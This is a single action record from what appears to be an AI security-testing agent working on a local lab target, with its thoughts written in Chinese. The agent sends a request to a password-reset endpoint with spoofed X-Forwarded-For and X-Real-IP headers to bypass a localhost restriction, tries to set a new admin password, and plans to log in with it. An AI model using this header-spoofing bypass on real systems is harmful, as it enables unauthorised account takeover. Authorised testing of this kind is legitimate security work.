# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 尝试X-Forwarded-For绕过/reset_password本地限制

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if password reset succeeds or access denied","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"X-Forwarded-For: 127.0.0.1\nX-Real-IP: 127.0.0.1","keyword":"password","method":"GET","query-params":"username=admin\u0026newpassword=AdminNewPass123!","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32834/reset_password"},"human_readable_thought":"尝试X-Forwarded-For绕过/reset_password本地限制","identifier":"reset_password_xff_bypass","next_movements":[{"content":"测试X-Forwarded-For头绕过/reset_password本地限制","id":"reset_pwd_xff_test","op":"add"},{"content":"若重置成功则用新密码登录admin验证","id":"reset_pwd_login_verify","op":"add"}]}
```

